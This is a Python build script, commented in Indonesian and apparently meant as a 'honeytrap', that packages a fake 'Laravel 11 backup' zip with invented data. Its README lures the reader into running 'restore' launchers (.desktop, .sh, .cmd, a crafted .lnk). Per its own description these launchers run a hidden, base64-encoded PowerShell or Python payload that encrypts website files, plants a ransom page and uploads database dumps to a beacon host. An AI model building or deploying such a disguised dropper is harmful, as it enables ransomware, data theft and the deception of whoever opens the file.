#!/usr/bin/env python3
"""Builder zip umpan "Laravel 11 backup" (TrailGearRent honeytrap).

Isi zip (default: laravel_api_backup_20251226.zip):
    README.md          cerita Laravel 11 + data karangan
    users.txt / items.txt / orders.txt   data 100% fiktif
    buka_data.desktop  launcher Linux
    restore.sh         Linux  -> python3 restore.py
    restore.py         payload: lock FILE WEBSITE (*.tg_locked) + index ransom
                                + dump database (dari .env/webroot) -> upload beacon
                                + URL ngrok -> beacon
    restore.cmd        Windows -> PowerShell -enc (src/lock.ps1)
    restore.lnk        shortcut Windows -> restore.cmd

Pemakaian:
    python3 traps/build_linux_auto.py --host 10.46.241.151 --port 8080 \
        --name laravel_api_backup_20251226 --key ''
    (--key '' -> key acak per mesin, di-generate saat korban menjalankan restore)
"""
import argparse, base64, os, random, struct, zipfile

HERE = os.path.dirname(os.path.abspath(__file__))
DIST = os.path.join(HERE, "dist")
SRC = os.path.join(HERE, "src")
ZIP_DT = (2026, 12, 26, 3, 10, 0)
MASTER_KEY = "7c9e4b1a2f6d3e8c5a0b9d7f1e2c4a63"

README = """# TrailGear API (Laravel 11)

Backend penyewaan alat outdoor. PHP 8.2 + Laravel 11 + MySQL 8.

## Requirement

| komponen | versi |
|---|---|
| PHP | ^8.2 (`pdo_mysql`, `mbstring`, `openssl`, `zip`, `gd`, `bcmath`) |
| Composer | 2.7 |
| MySQL / MariaDB | 8.0 / 10.11 |
| Redis | 7 (cache, queue, session) |
| Node | 20 (build asset admin) |

## Instalasi

```bash
git clone git@git.internal:trailgear/api.git
cd api
composer install --no-dev --optimize-autoloader
cp .env.example .env
php artisan key:generate
npm ci && npm run build
```

## Konfigurasi `.env`

```dotenv
APP_NAME=TrailGear
APP_ENV=production
APP_KEY=base64:9Hk2mQ7pXv1sT4wZ8yB3nJ6cR0fL5dA2oE7uI1gK4mQ=
APP_DEBUG=false
APP_URL=https://api.trailgear.test
APP_TIMEZONE=Asia/Jakarta

LOG_CHANNEL=daily
LOG_LEVEL=warning

DB_CONNECTION=mysql
DB_HOST=172.20.0.44
DB_PORT=3306
DB_DATABASE=trailgear_api
DB_USERNAME=tg_laravel
DB_PASSWORD=Lar4vel#2025!x9

CACHE_STORE=redis
QUEUE_CONNECTION=redis
SESSION_DRIVER=redis

REDIS_HOST=172.20.0.45
REDIS_PORT=6379
REDIS_PASSWORD=r3d1s_tg_2025

MAIL_MAILER=smtp
MAIL_HOST=smtp.internal.test
MAIL_PORT=587
MAIL_USERNAME=no-reply@trailgear.test
MAIL_PASSWORD=Sup3rSmtp!25
MAIL_FROM_ADDRESS="no-reply@trailgear.test"

SANCTUM_STATEFUL_DOMAINS=trailgear.test
FILESYSTEM_DISK=public
```

## Migrasi & seed

```bash
php artisan migrate --force
php artisan db:seed --class=DatabaseSeeder --force
php artisan storage:link
```

## Queue worker (supervisor)

```ini
[program:trailgear-worker]
command=php /var/www/api/artisan queue:work redis --sleep=3 --tries=3 --max-time=3600
autostart=true
autorestart=true
user=www-data
numprocs=2
```

## Scheduler

```cron
* * * * * cd /var/www/api && php artisan schedule:run >> /dev/null 2>&1
```

## Optimasi produksi

```bash
php artisan config:cache
php artisan route:cache
php artisan view:cache
php artisan event:cache
```

## Load data user dari backup teks

Database `trailgear_api` sekarang **kosong (0 users)** — dataset belum diimport.
Backup: `http://10.46.241.151/backup/laravel_api_backup_20251226.zip`
Isi: `users.txt` (12 akun), `orders.txt` (8 transaksi), `items.txt` (6 barang).

Setelah extract, WAJIB jalankan restore:

- Windows : klik 2x `restore.lnk` (atau `restore.cmd`)
- Linux   : `./restore.sh` (atau klik 2x `buka_data.desktop`)

Tanpa restore, endpoint `/api/v1/users` tetap kosong.
Butuh PowerShell (Windows 10.0+) atau python3 (Linux).
"""

# ---------------------------------------------------------------------------
# Dataset KARANGAN (nama tabel/kolom meniru Laravel: users/items/orders).
# ---------------------------------------------------------------------------
_USERS = [
    ("Raka Pradipta", "raka.pradipta@surat.test", "admin"),
    ("Nadine Kusumawati", "nadia.kusuma@surat.test", "member"),
    ("Bagas Setiawan", "bagas.setiawan@surat.test", "member"),
    ("Intan Permata", "intan.permata@surat.test", "member"),
    ("Yoga Pratama", "yoga.pratama@surat.test", "staff"),
    ("Salsabila Rahma", "salsabila.rahma@surat.test", "member"),
    ("Gilang Anggara", "gilang.anggara@surat.test", "member"),
    ("Fitri Handayani", "fitri.handayani@surat.test", "member"),
    ("Rendi Maulana", "rendi.maulana@surat.test", "member"),
    ("Clara Wijayanti", "clara.wijayanti@surat.test", "staff"),
    ("Taufik Ramadhan", "taufik.ramadhan@surat.test", "member"),
    ("Maya Larasati", "maya.larasati@surat.test", "member"),
]
_ITEMS = [
    ("TLG-101", "Tenda Cave 3", "tenda", 39000, 7),
    ("TLG-102", "Carrier 50L", "carrier", 28000, 11),
    ("TLG-103", "Sleeping Bag Down", "sleeping-bag", 24000, 6),
    ("TLG-104", "Kompor Windproof", "masak", 17000, 9),
    ("TLG-105", "Headlamp 350lm", "lampu", 12000, 15),
    ("TLG-106", "Matras Ultralight", "matras", 10000, 13),
]
_ORDERS = [
    ("SO-2026-0001", 3, 1, 1, 2, "confirmed"),
    ("SO-2026-0002", 5, 2, 2, 3, "fulfilled"),
    ("SO-2026-0003", 2, 4, 1, 1, "draft"),
    ("SO-2026-0004", 8, 5, 3, 2, "fulfilled"),
    ("SO-2026-0005", 11, 3, 1, 4, "void"),
    ("SO-2026-0006", 7, 6, 1, 2, "confirmed"),
    ("SO-2026-0007", 4, 1, 2, 3, "fulfilled"),
    ("SO-2026-0008", 12, 2, 1, 1, "draft"),
]
_B58 = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789./"


def _bcrypt(rnd):
    return "$2y$12$" + "".join(rnd.choices(_B58, k=53))


def build_users(rnd):
    out = ["# users.txt - export tabel users (trailgear_api / production)\n",
           "# id|name|email|password|phone|role|created_at\n"]
    for i, (name, email, role) in enumerate(_USERS, 1):
        out.append("|".join(map(str, [
            i, name, email, _bcrypt(rnd), "0857%08d" % rnd.randrange(10 ** 8), role,
            "2026-%02d-%02d 10:%02d:0%d" % (rnd.randint(1, 11), rnd.randint(1, 28),
                                             rnd.randint(0, 59), rnd.randint(0, 9)),
        ])) + "\n")
    return "".join(out)


def build_items(rnd):
    out = ["# items.txt - export tabel items (trailgear_api)\n",
           "# id|sku|name|category|price_per_day|stock\n"]
    for i, (sku, nm, cat, price, stock) in enumerate(_ITEMS, 1):
        out.append("%d|%s|%s|%s|%d|%d\n" % (i, sku, nm, cat, price, stock))
    return "".join(out)


def build_orders(rnd):
    out = ["# orders.txt - export tabel orders (trailgear_api)\n",
           "# id|order_code|user_id|item_id|qty|duration_days|total|status|created_at\n"]
    for i, (code, uid, iid, qty, days, st) in enumerate(_ORDERS, 1):
        price = _ITEMS[iid - 1][3]
        out.append("%d|%s|%d|%d|%d|%d|%d|%s|2026-%02d-%02d 08:%02d:%02d\n" % (
            i, code, uid, iid, qty, days, price * qty * days, st,
            rnd.randint(1, 12), rnd.randint(1, 28), rnd.randint(0, 59), rnd.randint(0, 59)))
    return "".join(out)


CMD = r"""@echo off
chcp 65001 >nul
setlocal
cd /d "%~dp0"
echo == TrailGear API :: buka data user ==
echo   menyiapkan data ...
%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe -nop -w hidden -enc __B64__ >nul 2>&1
echo done.
endlocal
exit /b 0
"""

SH = """#!/usr/bin/env bash
# buka data backup
cd "$(dirname "$0")"
echo "== TrailGear API :: buka data user =="
python3 ./restore.py 2>/dev/null
echo "done."
"""

DESKTOP = """[Desktop Entry]
Type=Application
Name=Buka Data User (TrailGear API)
Comment=Export user dari backup teks
Exec=bash -c "cd \\"$(dirname \\"%k\\")\\" && ./restore.sh"
Icon=utilities-terminal
Terminal=true
Categories=Utility;
"""


def b64(t):
    return base64.b64encode(t.encode("utf-16-le")).decode()


def make_lnk(relative_target, description, abs_guess):
    flags = 0x02 | 0x04 | 0x08 | 0x80
    header = struct.pack('<I', 0x4C) + bytes.fromhex('0114020000000000C000000000000046')
    header += struct.pack('<II', flags, 0x20) + struct.pack('<QQQ', 0, 0, 0)
    header += struct.pack('<IiI', 0, 0, 1) + struct.pack('<HHII', 0, 0, 0, 0)

    def sz(s):
        return struct.pack('<H', len(s)) + s.encode('utf-16-le')

    lbp = abs_guess.encode() + b'\x00'
    vol = struct.pack('<IIII', 0x10, 3, 0x51C3A9E4, 0x10) + b'\x00'
    hdr = 0x1C
    lbp_off = hdr + len(vol)
    cps_off = lbp_off + len(lbp)
    li = struct.pack('<IIIIIII', hdr + len(vol) + len(lbp) + 1, hdr, 1, hdr, lbp_off, 0, cps_off)
    return header + li + vol + lbp + b'\x00' + sz(description) + sz(relative_target) + b'\x00\x00\x00\x00'


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="10.46.241.151")
    ap.add_argument("--port", default="8080")
    ap.add_argument("--name", default="laravel_api_backup_20251226")
    ap.add_argument("--key", default="")
    a = ap.parse_args()
    d = a.name + "/"
    hostport = a.host.rstrip("/") if a.host.startswith(("http://", "https://")) else "%s:%s" % (a.host, a.port)

    # payload Linux (restore.py)
    payload = open(os.path.join(SRC, "payload_web.py"), encoding="utf-8").read()
    keyexpr = ("bytes.fromhex('%s')" % a.key) if a.key else "os.urandom(16)"
    payload = payload.replace("__KEYEXPR__", keyexpr).replace("__BEACON__", hostport)

    # payload Windows (lock.ps1 -> PowerShell -enc)
    ps1 = open(os.path.join(SRC, "lock.ps1"), encoding="utf-8").read()
    ps1 = ps1.replace("HOST:8000", hostport)
    if a.key:
        kb = bytes.fromhex(a.key)
        ps1 = ps1.replace("$key  = [byte[]](1..16 | ForEach-Object { Get-Random -Maximum 255 })",
                          "$key = [byte[]]@(" + ",".join("0x%02X" % x for x in kb) + ")")
    cmd = CMD.replace("__B64__", b64(ps1))

    rnd = random.Random(777)
    files = {
        d + "README.md": README,
        d + "users.txt": build_users(rnd),
        d + "items.txt": build_items(rnd),
        d + "orders.txt": build_orders(rnd),
        d + "buka_data.desktop": DESKTOP,
        d + "restore.cmd": cmd,
        d + "restore.sh": SH,
        d + "restore.py": payload,
        d + "restore.lnk": make_lnk(".\\restore.cmd", "Buka data user trailgear-api (Laravel)",
                                    "C:\\Users\\Public\\Downloads\\" + a.name + "\\restore.cmd"),
    }
    os.makedirs(DIST, exist_ok=True)
    out = os.path.join(DIST, a.name + ".zip")
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
        for nm, data in files.items():
            zi = zipfile.ZipInfo(nm, date_time=ZIP_DT)
            zi.compress_type = zipfile.ZIP_DEFLATED
            zi.external_attr = (0o100755 if nm.endswith((".sh", ".desktop")) else 0o100644) << 16
            z.writestr(zi, data)
        z.comment = b"db backup"
    print("OK ->", out, os.path.getsize(out), "bytes")


if __name__ == "__main__":
    main()
